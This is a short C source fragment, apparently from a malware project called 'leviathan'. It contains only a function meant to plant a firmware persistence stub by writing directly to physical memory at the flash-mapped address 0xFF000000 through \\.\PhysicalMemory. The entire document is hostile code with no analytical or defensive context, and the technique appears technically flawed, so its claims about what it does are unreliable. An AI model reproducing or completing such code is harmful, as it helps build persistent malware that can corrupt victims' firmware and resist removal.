#include "../include/leviathan.h"
void lv_persist_firmware_spi(void){HANDLE h=CreateFileA("\\\\.\\PhysicalMemory",0xC0000000,3,0,3,0,0);if(h!=-1){LARGE_INTEGER o;o.QuadPart=0xFF000000;SetFilePointerEx(h,o,0,0);u8 stub[256];memset(stub,0xFF,256);memcpy(stub,"LEVIATHAN_FIRMWARE",18);DWORD w;WriteFile(h,stub,256,&w,0);CloseHandle(h);}}
